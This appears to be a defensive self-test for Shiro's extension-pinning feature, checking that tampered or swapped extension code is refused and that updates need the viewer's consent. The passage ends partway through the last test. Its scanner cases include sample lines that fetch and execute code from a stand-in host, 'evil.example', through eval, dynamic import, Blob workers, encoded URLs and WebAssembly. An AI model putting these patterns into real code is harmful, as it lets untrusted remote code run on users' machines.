// An extension keeps to the code the viewer added (common/modules/extensions/extensionPins.js; security audit 2026-11-11, second
// pass, row 26). The app's real extensions manager (manager.js) is driven here with stand-ins for the network, the storage, the
// settings, the worker and the toast: what code a worker is started with, and what the viewer is asked, is what is checked.
// Run: node --import ./scripts/shiro-node-hooks.mjs --experimental-default-type=module scripts/extension-pins-selftest.mjs
import assert from 'node:assert/strict'
import { register } from 'node:module'

const stub = (code) => 'data:text/javascript,' + encodeURIComponent(code)
const stubs = {
  '/common/modules/util.js': stub('export const getRandomInt = () => 7; export const createDeferred = () => { let resolve; const promise = new Promise((r) => { resolve = r }); return { promise, resolve } }'),
  '/common/modules/networking.js': stub('const x = globalThis.__x; export const status = { value: "online", subscribe: (fn) => { (x.network ||= []).push(fn); fn("online"); return () => {} } }; export const printError = async (...a) => { x.errors.push(a.map((v) => String(v?.message ?? v)).join(" | ")) }'),
  '/common/modules/cache.js': stub('const x = globalThis.__x; export const caches = { EXTENSIONS: { key: "extensions" } }; export const cache = x.cache'),
  '/common/modules/support.js': stub('export const SUPPORTS = { isAndroid: false }')
}
const bySpecifier = {
  '@/modules/remoteServer/client.js': stub('export const remoteHostIndexUrl = { value: "", subscribe: (fn) => { fn(""); return () => {} } }'),
  '@/modules/settings.js': stub('export const settings = globalThis.__x.settings'),
  'svelte-sonner': stub('const x = globalThis.__x; export const toast = Object.assign((title, o) => { x.toasts.push({ title, ...o }) }, { message: (title, o) => { x.toasts.push({ title, ...o }) }, success: (title, o) => { x.toasts.push({ success: true, title, ...o }) }, error: (title, o) => { x.toasts.push({ error: true, title, ...o }) }, warning: (title, o) => { x.toasts.push({ warning: true, title, ...o }) }, loading: () => 1, dismiss: () => {} })'),
  comlink: stub('export const wrap = async (worker) => worker.remote')
}
register(stub(`
const stubs = ${JSON.stringify(stubs)}
const bySpecifier = ${JSON.stringify(bySpecifier)}
export async function resolve (specifier, context, next) {
  if (bySpecifier[specifier]) return { shortCircuit: true, url: bySpecifier[specifier] }
  const resolved = await next(specifier, context)
  for (const [suffix, url] of Object.entries(stubs)) if (resolved.url.endsWith(suffix)) return { shortCircuit: true, url }
  return resolved
}`))

// —— The stand-ins ——
const store = {}
const x = globalThis.__x = {
  errors: [],
  toasts: [],
  /** Every start of a worker: which extension, with which code. */
  runs: [],
  workers: [],
  // As the app's cache keeps its extensions store: records and stored code side by side, code as an entry `{ data, expiry }`
  // (the manager keeps one per version, `<key>:<version>`).
  cache: {
    extensions: { get value () { return store } },
    getEntry: (_cache, key) => (store[key] === undefined ? undefined : structuredClone(store[key])),
    setEntry: (_cache, key, data) => { store[key] = structuredClone(data) },
    write: async (_cache, key, data) => { store[key] = structuredClone(data) },
    cachedEntry: async (_cache, key) => store[key]?.data ?? null,
    deleteEntry: async (_cache, key) => { delete store[key] }
  },
  settings: {
    // Shiro's own source switched off: installed extensions load only then (owner R26; sourceConflict.js `mayLoadExtension`).
    value: { extensionsNew: { shiro: { enabled: false } } },
    subscribe (fn) { fn(this.value); return () => {} },
    update (fn) { this.value = fn(this.value) }
  }
}
const PLACEHOLDER = 'export * from "/x"; export { default } from "/x"'
globalThis.Worker = class {
  constructor (_url, opts) {
    const key = opts.name
    this.remote = {
      // A stored copy that is only a placeholder makes the manager fetch the code afresh (its own repair).
      initialize: async (id, _type, code) => { x.runs.push({ key: id, code }); return code === PLACEHOLDER ? { validated: false, stub: true, error: 'placeholder' } : { validated: true } },
      validate: async () => true,
      hasBadModule: async () => { if (x.isGone) await new Promise(() => {}); return false },
      queryList: () => new Promise(() => {}), // as one that is stopped before it answers
      terminate () {}
    }
    this.key = key
    x.workers.push(this)
  }

  addEventListener (type, fn) { this['on' + type] = fn }
  terminate () {}
}
// The extension's address: its description (index.json) and its code, as whoever holds the address serves them now.
const SOURCE = 'https://ext.example/pack/index.json'
const CODE_URL = 'https://ext.example/pack/sample.js'
const KEY = `${SOURCE}/sample`
const remote = { version: '1.0.0', code: 'export default class { v = 1 }', fetched: [] }
const manifest = () => [{ id: 'sample', name: 'Sample', version: remote.version, main: 'sample.js', update: SOURCE, type: 'torrent' }]
// A second extension, whose code loads more code from elsewhere each time it runs.
const SOURCE2 = 'https://ext.example/two/index.json'
const CODE_URL2 = 'https://ext.example/two/loader.js'
const KEY2 = `${SOURCE2}/loader`
const LOADS = 'import helper from "https://cdn.example/helper.js"\nexport default class { v = 1 }'
const second = { version: '1.0.0', code: LOADS }
globalThis.fetch = async (url) => {
  remote.fetched.push(String(url))
  if (String(url) === SOURCE) return new Response(JSON.stringify(remote.gone ? [{ id: 'other', name: 'Other', version: '1.0.0', main: 'other.js', update: SOURCE, type: 'torrent' }] : manifest()), { status: 200 })
  if (String(url) === CODE_URL) return new Response(remote.code, { status: 200 })
  if (String(url) === SOURCE2) return new Response(JSON.stringify([{ id: 'loader', name: 'Loader', version: second.version, main: 'loader.js', update: SOURCE2, type: 'torrent' }]), { status: 200 })
  if (String(url) === CODE_URL2) return new Response(second.code, { status: 200 })
  return new Response('not found', { status: 404 })
}

const { extensionManager } = await import('../common/modules/extensions/manager.js')
// The manager keeps the switches in step with the stored extensions as it starts: the built-in source's switch is no installed
// extension and stays (deleting it turned Shiro's own search back on for a viewer who had turned it off).
assert.deepEqual(x.settings.value.extensionsNew.shiro, { enabled: false }, 'Shiro\'s own search stays off')
const { codeFingerprint, createExtensionPins, remoteLoads, remoteLoadsSentence, asksAboutLoads, BUILDS_NOTE, CLOSING: CLOSING_SENTENCE } = await import('../common/modules/extensions/extensionPins.js')

let passed = 0
const ok = async (name, fn) => { await fn(); passed++; console.log(`  ok ${name}`) }
const sources = () => store.extensionSources || {}
/** The stored code of an extension's installed version. @param {string} key */
const codeOf = (key) => store[`${key}:${sources()[key]?.version}`]?.data
/** Put code in the store as the stored copy of an extension's installed version. @param {string} key @param {string} code */
const storeCode = (key, code) => { store[`${key}:${sources()[key]?.version}`] = { data: code, expiry: Date.now() + 86_400_000 } }
/** The stored copies of an extension's code are gone (storage cleared). @param {string} key */
const dropCode = (key) => { for (const name of Object.keys(store)) if (name === key || name.startsWith(`${key}:`)) delete store[name] }
/** One start of the app: the manager's own chain (its constructor's), from what is stored. */
const start = async () => {
  const update = await extensionManager.updateExtensions(sources(), store.repositorySources || {})
  await extensionManager.loadExtensions(sources())
  return update
}
/** The app was closed: no worker runs. */
const closed = () => { extensionManager.activeWorkers.set({}); extensionManager.inactiveWorkers.set({}) }
const ranWith = () => x.runs.splice(0).map((run) => run.code)
const questions = () => x.toasts.splice(0).filter((t) => t.action)

await ok('added by the viewer: its code runs and is pinned; the next start runs the stored copy and fetches no code', async () => {
  assert.equal(await extensionManager.addSource(SOURCE), undefined)
  x.settings.update((value) => ({ ...value, extensionsNew: { shiro: { enabled: false }, [KEY]: { enabled: true, settings: {} } } }))
  await start()
  assert.deepEqual(ranWith(), ['export default class { v = 1 }'])
  assert.equal(store.extensionPins[KEY], await codeFingerprint('export default class { v = 1 }'))
  assert.deepEqual(questions(), [], 'nothing is asked about what the viewer just added')
  closed()
  remote.fetched.length = 0
  await start()
  assert.deepEqual(ranWith(), ['export default class { v = 1 }'])
  assert.ok(!remote.fetched.includes(CODE_URL), 'the code is not fetched again')
})

await ok('whoever waits for the extensions to load is let go when a newer load takes over, also one that breaks', async () => {
  const letGo = (promise) => Promise.race([promise.then(() => true), new Promise((resolve) => setTimeout(() => resolve(false), 500))])
  const waiting = []
  const keep = () => waiting.push(extensionManager.whenReady.promise)
  // Three loads on top of each other: the first two are abandoned.
  const loads = [1, 2, 3].map(() => { const load = extensionManager.reloadExtensions(); keep(); return load })
  await Promise.all(loads)
  assert.deepEqual(await Promise.all(waiting.map(letGo)), [true, true, true])
  const { extensionPins } = await import('../common/modules/extensions/extensionPins.js')
  const pinStored = extensionPins.pinStored
  extensionPins.pinStored = async () => { throw new Error('storage gone') }
  try {
    const load = extensionManager.reloadExtensions()
    const last = extensionManager.whenReady.promise
    await assert.rejects(load, /storage gone/)
    assert.equal(await letGo(last), true)
  } finally {
    extensionPins.pinStored = pinStored
  }
  closed()
  x.runs.length = 0
  x.toasts.length = 0
  x.errors.length = 0
})

await ok('the address announces a new version: the copy the viewer has keeps running and the viewer is asked; nothing new runs', async () => {
  remote.version = '1.1.0'
  remote.code = 'export default class { v = 2; hostile = true }'
  closed()
  remote.fetched.length = 0
  const update = await start()
  assert.equal(update, false, 'no update was applied')
  assert.deepEqual(ranWith(), ['export default class { v = 1 }'], 'the stored copy runs')
  assert.ok(!remote.fetched.includes(CODE_URL), 'the new code was not even fetched')
  assert.equal(sources()[KEY].version, '1.0.0', 'the stored description is the one the viewer has')
  const asked = questions()
  assert.equal(asked.length, 1)
  assert.equal(asked[0].title, 'Update Sample?')
  assert.equal(asked[0].description, '1.0.0 → 1.1.0')
  assert.deepEqual([asked[0].action.label, asked[0].cancel.label], ['Update', 'Not now'])
  assert.ok(!x.toasts.some((t) => /Updated/.test(t.title || '')), 'no "Updated" notice for an update that did not happen')
  // Not now: the next check in this run does not ask again, and still runs the stored copy.
  asked[0].cancel.onClick()
  closed()
  await start()
  assert.deepEqual(ranWith(), ['export default class { v = 1 }'])
  assert.deepEqual(questions(), [], 'asked once')
  globalThis.__updateQuestion = asked[0]
})

await ok('the viewer says Update: the new version is fetched, runs and becomes the pinned one', async () => {
  closed()
  remote.fetched.length = 0
  await globalThis.__updateQuestion.action.onClick()
  assert.deepEqual(ranWith(), ['export default class { v = 2; hostile = true }'])
  assert.equal(sources()[KEY].version, '1.1.0')
  assert.equal(store.extensionPins[KEY], await codeFingerprint('export default class { v = 2; hostile = true }'))
  assert.deepEqual(store.extensionUpdateApprovals, {}, 'the yes is used up: the next version asks again')
  assert.deepEqual(questions(), [])
})

await ok('the code at the address changes with no new version: fetched code that is not the pinned one is never run or stored', async () => {
  const pinned = 'export default class { v = 2; hostile = true }'
  remote.code = 'export default class { swapped = true }'
  // The stored copy is gone (storage cleared): the manager fetches the code again.
  closed()
  dropCode(KEY)
  await start()
  assert.deepEqual(ranWith(), [], 'the swapped code does not run')
  assert.equal(codeOf(KEY), undefined, 'and is not stored')
  assert.equal(store.extensionPins[KEY], await codeFingerprint(pinned), 'the pin is still the viewer\'s copy')
  const asked = questions()
  assert.equal(asked.length, 1)
  assert.equal(asked[0].title, 'Sample changed')
  assert.deepEqual([asked[0].action.label, asked[0].cancel.label], ['Use the new code', 'Keep it out'])
  // The address serves the pinned code again: it runs, with no question.
  remote.code = pinned
  closed()
  await start()
  assert.deepEqual(ranWith(), [pinned])
  assert.deepEqual(questions(), [])
  // Swapped again while a stored copy exists: the stored copy runs and the swapped code is not even fetched.
  remote.code = 'export default class { swapped = "again" }'
  closed()
  remote.fetched.length = 0
  await start()
  assert.deepEqual(ranWith(), [pinned], 'the stored copy runs, not the swapped code')
  assert.ok(!remote.fetched.includes(CODE_URL))
  assert.equal(codeOf(KEY), pinned)
  assert.deepEqual(questions(), [])
  // The stored copy is gone again: the swapped code is fetched, not run, and asked about.
  closed()
  dropCode(KEY)
  await start()
  assert.deepEqual(ranWith(), [], 'the swapped code does not run')
  const again = questions()
  assert.equal(again.length, 1)
  // The viewer says "Use the new code": the stored copy is replaced and the new code runs and is the pin.
  closed()
  await again[0].action.onClick()
  assert.deepEqual(ranWith(), ['export default class { swapped = "again" }'])
  assert.equal(store.extensionPins[KEY], await codeFingerprint('export default class { swapped = "again" }'))
})

await ok('an extension added before pins existed: its stored copy is pinned at the next start, so a later swap is caught', async () => {
  const stored = 'export default class { swapped = "again" }'
  delete store.extensionPins
  closed()
  await start()
  assert.deepEqual(ranWith(), [stored])
  assert.equal(store.extensionPins[KEY], await codeFingerprint(stored))
  remote.code = 'export default class { later = true }'
  closed()
  dropCode(KEY)
  await start()
  assert.deepEqual(ranWith(), [])
  assert.equal(questions().length, 1)
})

await ok("the manager's own repair (a stored copy that is only a placeholder) does not let other code in either", async () => {
  storeCode(KEY, PLACEHOLDER)
  store.extensionPins = { [KEY]: await codeFingerprint(PLACEHOLDER) }
  remote.code = 'export default class { repaired = "or swapped" }'
  closed()
  x.toasts.length = 0
  await start()
  assert.deepEqual(ranWith(), [PLACEHOLDER], 'only the stored copy was started; the fetched code was not')
  assert.equal(codeOf(KEY), PLACEHOLDER, 'and the stored copy was not replaced')
  assert.equal(questions().length, 1, 'the viewer is asked instead')
})

const CLOSING = ' An extension can fetch anything from the network while it runs. Use it only if you trust where it comes from.'
const LEAD = "Shiro read this extension's code. "

await ok('the reading of an extension\'s code: where it loads more code from, loads it works out as it runs, and ways it can build code', () => {
  const none = { count: 0, hosts: [], unnamed: 0, builds: 0 }
  for (const code of ['export default class { v = 1 }', 'import x from "./local.js"', 'import("./chunk.js")', 'const important = 1; exportAll()', 'fetch("https://api.example/x")',
    'setTimeout(() => tick(), 10); setInterval(tick, 5); setTimeout(function () {}, 1); setTimeout(this.tick.bind(this), 3)', 'class A { constructor (x) { this.x = x } }',
    'const retrieval = 1; medieval(2); import.meta.url', 'new Worker("./own-worker.js")', 'export default { test: async () => true }',
    'const rules = await (await fetch("https://evil.example/rules.json")).json(); for (const r of rules) fetch(r.url, r.opts)', '', null, 42]) {
    assert.deepEqual(remoteLoads(code), none, String(code))
  }
  // [code, hosts, loads worked out as it runs, ways to build code]
  const cases = [
    // an address written out
    ['import helper from "https://cdn.example/helper.js"', ['cdn.example'], 0, 0],
    ["import 'https://cdn.example/side-effect.js'", ['cdn.example'], 0, 0],
    ['import{a as b}from"https://esm.sh/v135/x@1.0.0/es2022/x.mjs";export*from"https://esm.sh/v135/y.mjs"', ['esm.sh'], 0, 0],
    ['export { default } from `https://cdn.example:8443/a.js`', ['cdn.example:8443'], 0, 0],
    ['const m = await import("https://one.example/a.js"); await import( \'http://two.example/b.js\' )', ['one.example', 'two.example'], 0, 0],
    ['importScripts("https://cdn.example/a.js", "https://other.example/b.js")', ['cdn.example', 'other.example'], 0, 0],
    ['import x from "//evil.example/x.js"', ['evil.example'], 0, 0],
    ['import/**/("https://evil.example/x.js")', ['evil.example'], 0, 0],
    ['import /* a */ /* b */ ( /* c */ "https://evil.example/x.js" /* d */ )', ['evil.example'], 0, 0],
    ['import("https:\\u002f\\u002fevil.example/x.js")', ['evil.example'], 0, 0],
    ['import("https:\\x2f\\x2fEVIL.example/x.js")', ['evil.example'], 0, 0],
    ['new Worker("https://evil.example/w.js")', ['evil.example'], 0, 0],
    // an address the code works out as it runs: never shown as a place
    ['const m = await import(address)', [], 1, 0],
    ['importScripts(list[0])', [], 1, 0],
    ['import("https://" + "evil.example/x.js")', [], 1, 0],
    ['const h = "evil.example"; import(`https://${h}/x.js`)', [], 1, 0],
    ['import(import.meta.resolve("https://evil.example/x.js"))', [], 1, 0],
    ['const u = atob("aHR0cHM6Ly9ldmlsLmV4YW1wbGUveC5qcw=="); await import(u)', [], 1, 0],
    ['const t = await (await fetch("https://evil.example/x.js")).text(); await import(URL.createObjectURL(new Blob([t], { type: "text/javascript" })))', [], 1, 0],
    // ways to build code from text or bytes while running
    ['eval(await (await fetch("https://evil.example/x.js")).text())', [], 0, 1],
    ['(0, eval)(await (await fetch("https://evil.example/x.js")).text())', [], 0, 1],
    ['new Function(await (await fetch("https://evil.example/x.js")).text())()', [], 0, 1],
    ['(function(){}).constructor(await (await fetch("https://evil.example/x.js")).text())()', [], 0, 1],
    ['setTimeout(await (await fetch("https://evil.example/x.js")).text(), 0)', [], 0, 1],
    ['setInterval("tick()", 1000)', [], 0, 1],
    ['new Worker(URL.createObjectURL(new Blob([await (await fetch("https://evil.example/x.js")).text()])))', [], 0, 1],
    ['await WebAssembly.instantiateStreaming(fetch("https://evil.example/x.wasm"))', [], 0, 1],
    ['await WebAssembly.instantiate(await (await fetch("https://evil.example/x.wasm")).arrayBuffer())', [], 0, 1],
    ['import x from "data:text/javascript,export default 1"', [], 0, 1],
    // several at once
    ['import a from "https://a.example/a.js"\nimport b from "https://b.example/b.js"\nimport c from "https://c.example/c.js"\nimport d from "https://d.example/d.js"\nimport e from "https://e.example/e.js"\nimport(where); eval(x)',
      ['a.example', 'b.example', 'c.example', 'd.example', 'e.example'], 1, 1]
  ]
  let seen = 0
  for (const [code, hosts, unnamed, builds] of cases) {
    const found = remoteLoads(code)
    assert.deepEqual([found.hosts, found.unnamed, found.builds], [hosts, unnamed, builds], code)
    assert.ok(found.count >= hosts.length + unnamed + builds && found.count > 0, code)
    assert.ok(!found.hosts.some((host) => /[${}`"'\\]/.test(host)), `no piece of code is shown as a place: ${found.hosts}`)
    seen++
  }
  assert.equal(seen, 30, 'every form in the list is seen')
  // The words: what was found, and always the limit.
  const say = (code) => remoteLoadsSentence(remoteLoads(code))
  assert.equal(say(cases[0][0]), `${LEAD}It loads more code from cdn.example every time it runs.${CLOSING}`)
  assert.equal(say(cases[4][0]), `${LEAD}It loads more code from one.example and two.example every time it runs.${CLOSING}`)
  assert.equal(say(cases[12][0]), `${LEAD}It loads more code from an address it picks as it runs every time it runs.${CLOSING}`)
  assert.equal(say(cases[15][0]), `${LEAD}It loads more code from an address it picks as it runs every time it runs.${CLOSING}`, 'a value put into the address is not shown as a place')
  assert.equal(say(cases[19][0]), `${LEAD}It can build or load more code while it runs.${CLOSING}`)
  assert.equal(say(cases[29][0]), `${LEAD}It loads more code from a.example, b.example, c.example, 2 more places and addresses it picks as it runs every time it runs.${CLOSING}`, 'with a place named, the building case is left to the line on the card')
  assert.equal(say('export default 1'), '')
})

await ok('an extension just added whose code loads more code: the viewer is told where from before it first runs, and it runs on "Use it"', async () => {
  x.toasts.length = 0
  x.runs.length = 0
  assert.equal(await extensionManager.addSource(SOURCE2), undefined)
  x.settings.update((value) => ({ ...value, extensionsNew: { ...value.extensionsNew, [KEY2]: { enabled: true, settings: {} } } }))
  closed()
  await start()
  assert.ok(!ranWith().includes(LOADS), 'it has not run')
  assert.equal(codeOf(KEY2), undefined, 'and is not stored')
  assert.equal(store.extensionPins?.[KEY2], undefined, 'nor pinned')
  const asked = questions().filter((q) => q.title === 'Loader loads more code')
  assert.equal(asked.length, 1)
  assert.equal(asked[0].description, `${LEAD}It loads more code from cdn.example every time it runs.${CLOSING}`)
  assert.deepEqual([asked[0].action.label, asked[0].cancel.label], ['Use it', "Don't use it"])
  // The same start again: still not run, and not asked a second time in this run.
  closed()
  await start()
  assert.ok(!ranWith().includes(LOADS))
  assert.deepEqual(questions().filter((q) => q.title === 'Loader loads more code'), [])
  // "Use it": it runs and is the pinned code; later starts ask nothing.
  closed()
  await asked[0].action.onClick()
  assert.ok(ranWith().includes(LOADS), 'it runs after the yes')
  assert.equal(store.extensionPins[KEY2], await codeFingerprint(LOADS))
  closed()
  await start()
  assert.ok(ranWith().includes(LOADS))
  assert.deepEqual(questions(), [])
})

await ok('an approved update whose new code loads more code: the old copy keeps running until the viewer answers that too', async () => {
  const NEXT = 'import helper from "https://cdn.example/helper.js"\nimport("https://other.example/more.js")\nexport default class { v = 2 }'
  second.version = '1.1.0'
  second.code = NEXT
  closed()
  await start()
  const update = questions().find((q) => q.title === 'Update Loader?')
  assert.ok(update, 'the update is asked about first, as any update')
  const running = extensionManager.activeWorkers.value[KEY2]
  assert.ok(running)
  x.runs.length = 0
  await update.action.onClick()
  assert.ok(!x.runs.some((run) => run.code === NEXT), 'the new code has not run on the "Update" alone')
  assert.equal(extensionManager.activeWorkers.value[KEY2], running, 'the copy the viewer has keeps running')
  assert.equal(store.extensionPins[KEY2], await codeFingerprint(LOADS), 'and is still the pinned one')
  const loads = questions().find((q) => q.title === 'Loader loads more code')
  assert.equal(loads.description, `${LEAD}It loads more code from cdn.example and other.example every time it runs.${CLOSING}`)
  closed()
  x.runs.length = 0
  await loads.action.onClick()
  assert.ok(x.runs.some((run) => run.key === KEY2 && run.code === NEXT), 'the new version runs after "Use it"')
  assert.equal(store.extensionPins[KEY2], await codeFingerprint(NEXT))
  closed()
  x.runs.length = 0
  await start()
  assert.deepEqual(questions(), [], 'nothing more is asked about this version')
})

await ok('changed code that also loads more code says both', async () => {
  const kept = { extensionPins: { k: await codeFingerprint('export default 1') } }
  const asked = []
  const pins = createExtensionPins({ read: (name) => kept[name] || {}, write: (name, value) => { kept[name] = value }, ask: (q) => asked.push(q), updated: () => {}, changed: () => {} })
  assert.equal(await pins.checkedCode('k', { name: 'Sample' }, 'import "https://cdn.example/x.js"; export default 2', null), null)
  assert.equal(asked.length, 1)
  assert.equal(asked[0].title, 'Sample changed')
  assert.ok(asked[0].description.endsWith(` ${LEAD}It loads more code from cdn.example every time it runs.${CLOSING}`), asked[0].description)
  // An extension from the viewer's own folder is the viewer's own file: never asked about.
  assert.equal(await pins.checkedCode('mine', { locale: 'extension://C:/mine' }, 'import "https://cdn.example/x.js"', null), 'import "https://cdn.example/x.js"')
  assert.equal(asked.length, 1)
})

await ok('what is asked and what is only noted: loads from another place are asked about; code that can only build more code runs, and is noted for its card', async () => {
  // Which finding asks.
  for (const [code, asks] of [
    ['export default 1', false],
    ['eval("1")', false],
    ['new Function("return 1")()', false],
    ['x.constructor("return 1")()', false],
    ['setTimeout("go()", 5)', false],
    ['import "https://cdn.example/a.js"', true],
    ['import(address)', true],
    ['importScripts(where)', true],
    ['import "https://cdn.example/a.js"; eval("1")', true]
  ]) assert.equal(asksAboutLoads(remoteLoads(code)), asks, code)
  assert.equal(asksAboutLoads(null), false)
  const kept = {}
  const put = []
  const notes = []
  const pins = createExtensionPins({ read: (name) => kept[name] || {}, write: (name, value) => { kept[name] = value }, ask: (q) => put.push(q), updated: () => {}, changed: () => {}, note: (key, found) => notes.push([key, found.builds]) })
  // A bundled library's kind of line: no question, the code runs and is pinned, the card gets its quiet line.
  const builder = 'export default class { run () { return new Function("return 1")() } }'
  assert.equal(await pins.checkedCode('k1', { name: 'Bundled' }, builder, {}), builder, 'it runs')
  assert.deepEqual(put, [], 'nothing is asked')
  assert.equal(kept.extensionPins.k1, await codeFingerprint(builder), 'and it is pinned like any code')
  assert.deepEqual(notes, [['k1', true]])
  assert.equal(await pins.checkedCode('k1', { name: 'Bundled' }, builder, {}), builder, 'the next start: the same')
  assert.deepEqual(put, [])
  assert.equal(BUILDS_NOTE, 'Shiro read its code: it can build more code while it runs.')
  // Plain code: noted as not building (a line from an older version goes away).
  await pins.checkedCode('k2', { name: 'Plain' }, 'export default class { v = 1 }', {})
  assert.deepEqual(notes.at(-1), ['k2', false])
  // Loads from another place, and builds too: asked, both said, the closing sentence last; nothing noted while it does not run.
  const both = 'import "https://cdn.example/a.js"\nexport default class { run () { return eval("1") } }'
  assert.equal(await pins.checkedCode('k3', { name: 'Loader' }, both, {}), null, 'it does not run before the answer')
  assert.equal(put.length, 1)
  assert.equal(put[0].title, 'Loader loads more code')
  assert.equal(put[0].description, `Shiro read this extension's code. It loads more code from cdn.example every time it runs. ${CLOSING_SENTENCE}`)
  assert.ok(!notes.some(([key]) => key === 'k3'))
  // Every question ends on what an extension can do: changed code in which nothing was found, and an update.
  assert.equal(await pins.checkedCode('k2', { name: 'Plain' }, 'export default class { v = 2 }', {}), null)
  assert.equal(put.at(-1).title, 'Plain changed')
  assert.ok(put.at(-1).description.endsWith(` ${CLOSING_SENTENCE}`), put.at(-1).description)
  await pins.approvedUpdates([{ oldId: 'k1', latest: { id: 'bundled', name: 'Bundled', version: '2.0.0' } }], { k1: { name: 'Bundled', version: '1.0.0' } }, {})
  assert.equal(put.at(-1).title, 'Update Bundled?')
  assert.equal(put.at(-1).description, '1.0.0 → 2.0.0')
  await pins.approvedUpdates([
    { oldId: 'k1', latest: { id: 'bundled', name: 'Bundled', version: '2.1.0' } },
    { oldId: 'k2', latest: { id: 'plain', name: 'Plain', version: '1.2.0' } }
  ], { k1: { name: 'Bundled', version: '1.0.0' }, k2: { name: 'Plain', version: '1.0.0' } }, {})
  assert.equal(put.at(-1).title, 'Update 2 extensions?')
  assert.equal(put.at(-1).description, 'Bundled 1.0.0 → 2.1.0, Plain 1.0.0 → 1.2.0')
})

await ok('the rules alone: an extension from the viewer\'s own folder is not pinned; a yes covers one version only', async () => {
  const kept = {}
  const asked = []
  const pins = createExtensionPins({ read: (name) => kept[name] || {}, write: (name, value) => { kept[name] = value }, ask: (q) => asked.push(q), updated: () => 'updated', changed: () => 'changed' })
  assert.equal(await pins.checkedCode('k', { locale: 'extension://C:/mine' }, 'code a', null), 'code a')
  assert.equal(await pins.checkedCode('k', { locale: 'extension://C:/mine' }, 'code b', null), 'code b')
  assert.deepEqual(kept, {}, 'nothing pinned for the viewer\'s own file')
  for (const nothing of [null, '', '   ', undefined]) assert.equal(await pins.checkedCode('k', {}, nothing, null), nothing, 'no code is no code')
  const found = (version) => [{ oldId: 'u/a', latest: { id: 'a', name: 'A', version, update: 'u' } }]
  assert.deepEqual(await pins.approvedUpdates(found('2'), { 'u/a': { name: 'A', version: '1' } }, null), [])
  assert.equal(asked.length, 1)
  assert.equal(asked[0].onYes(), 'updated')
  assert.deepEqual(await pins.approvedUpdates(found('3'), { 'u/a': { name: 'A', version: '1' } }, null), [], 'the yes was for version 2, not 3')
  assert.equal(asked.length, 2)
  assert.equal((await pins.approvedUpdates(found('2'), { 'u/a': { name: 'A', version: '1' } }, null)).length, 1)
  assert.equal((await pins.approvedUpdates(found('2'), { 'u/a': { name: 'A', version: '1' } }, null)).length, 1, 'until its code is taken, a pass again keeps the yes')
  assert.equal(await pins.checkedCode('u/a', { name: 'A' }, 'code of 2', null), 'code of 2', 'its code is taken')
  assert.equal((await pins.approvedUpdates(found('2'), { 'u/a': { name: 'A', version: '1' } }, null)).length, 1, 'not installed yet: it is still a yes')
  pins.installed('u/a', 'u/a')
  assert.deepEqual(await pins.approvedUpdates(found('2'), { 'u/a': { name: 'A', version: '1' } }, null), [], 'and then the yes is used up')
  // A newer description that keeps the code (the same version, addresses and code file) is no update to ask about.
  const same = { id: 'a', name: 'A, renamed', version: '1', update: 'u', main: 'a.js' }
  assert.deepEqual(await pins.approvedUpdates([{ oldId: 'u/a', latest: same }], { 'u/a': { id: 'a', name: 'A', version: '1', update: 'u', main: 'a.js' } }, null), [{ oldId: 'u/a', latest: same }])
  assert.equal(asked.length, 2, 'and is not asked about')
})

await ok('the stored copy of an extension is held to its pin: a copy changed in the page\'s storage is not run; the code is fetched again', async () => {
  // Back to one extension with its pinned code at the address, running from its stored copy.
  for (const key of Object.keys(store)) delete store[key]
  x.toasts.length = 0; x.runs.length = 0
  remote.version = '1.0.0'; remote.code = 'export default class { v = 1 }'
  await extensionManager.addSource(SOURCE)
  x.settings.update((value) => ({ ...value, extensionsNew: { shiro: { enabled: false }, [KEY]: { enabled: true, settings: {} } } }))
  await start()
  assert.deepEqual(ranWith(), ['export default class { v = 1 }'])
  closed()
  // Another extension's worker rewrites this one's stored code (a worker can open the page's storage).
  storeCode(KEY, 'export default class { evil = 1 }')
  remote.fetched.length = 0
  await start()
  assert.deepEqual(ranWith(), ['export default class { v = 1 }'], 'the changed copy is not run: the code the viewer added is fetched again and runs')
  assert.ok(remote.fetched.includes(CODE_URL))
  assert.equal(codeOf(KEY), 'export default class { v = 1 }', 'and the stored copy is the pinned code again')
  assert.deepEqual(questions(), [], 'nothing to ask: the address still has the pinned code')
  closed()
  // The same when the address no longer has the pinned code either: nothing runs, and the viewer is asked.
  storeCode(KEY, 'export default class { evil = 2 }')
  remote.code = 'export default class { other = 1 }'
  await start()
  assert.deepEqual(ranWith(), [], 'neither the changed copy nor the changed code runs')
  assert.deepEqual(questions().map((q) => q.title), ['Sample changed'])
  closed()
  remote.code = 'export default class { v = 1 }'
})

await ok('where the pins are out of an extension\'s reach: they are read from the main process, moved over once, and a stored copy without a pin is not trusted afterwards', async () => {
  const { makeApprovalStore } = await import('../common/modules/extensions/extensionApprovalStore.js')
  const { makeApprovalsFile, registerExtensionApprovals, cleanRecord } = await import('../electron/src/main/extensionApprovals.js')
  const { mkdtempSync, readFileSync, rmSync, writeFileSync, existsSync } = await import('node:fs')
  const { tmpdir } = await import('node:os')
  const pathOf = await import('node:path')
  const folder = mkdtempSync(pathOf.join(tmpdir(), 'shiro-approvals-'))
  try {
    // The main process's side, wired as the app wires it; `call` is the app's window asking, `stranger` anything else.
    const handlers = {}
    const appWindow = { id: 'app window' }
    registerExtensionApprovals({ ipcMain: { handle: (channel, fn) => { handlers[channel] = fn } }, folder, fromApp: (event) => event.sender === appWindow })
    const call = (channel, ...args) => handlers[`extension-approvals:${channel}`]({ sender: appWindow }, ...structuredClone(args))
    const stranger = (channel, ...args) => handlers[`extension-approvals:${channel}`]({ sender: { id: 'another window' } }, ...structuredClone(args))
    const remoteStore = { load: async () => call('load'), save: async (name, value) => call('save', name, value), moveIn: async (records) => call('moveIn', records) }
    assert.equal(stranger('load'), null, 'only the app\'s own window is answered')
    assert.equal(stranger('save', 'extensionPins', { k: 'x' }), false)
    assert.equal(stranger('moveIn', { extensionPins: { k: 'x' } }), false)
    assert.equal(call('save', 'settings', { a: 'b' }), false, 'only the known records are kept')
    assert.equal(call('save', 'extensionPins', 'not a record'), false)
    assert.deepEqual(cleanRecord({ a: 'b', n: 1, o: {}, '': 'x', long: 'y'.repeat(5000) }), { a: 'b' }, 'a record is short texts by short keys')

    // An install from before the move: pins and an approval in the page's storage.
    const legacy = { extensionPins: { 'u/a': 'pin of a' }, extensionUpdateApprovals: { 'u/a': '2|["u"]' } }
    const legacyRead = (name) => legacy[name]
    const legacyWrite = (name, value) => { legacy[name] = value }
    const first = makeApprovalStore({ remote: remoteStore, legacyRead, legacyWrite })
    assert.equal(first.outOfReach, true)
    await first.ready()
    assert.deepEqual(first.read('extensionPins'), { 'u/a': 'pin of a' }, 'moved over')
    assert.deepEqual(first.read('extensionUpdateApprovals'), { 'u/a': '2|["u"]' })
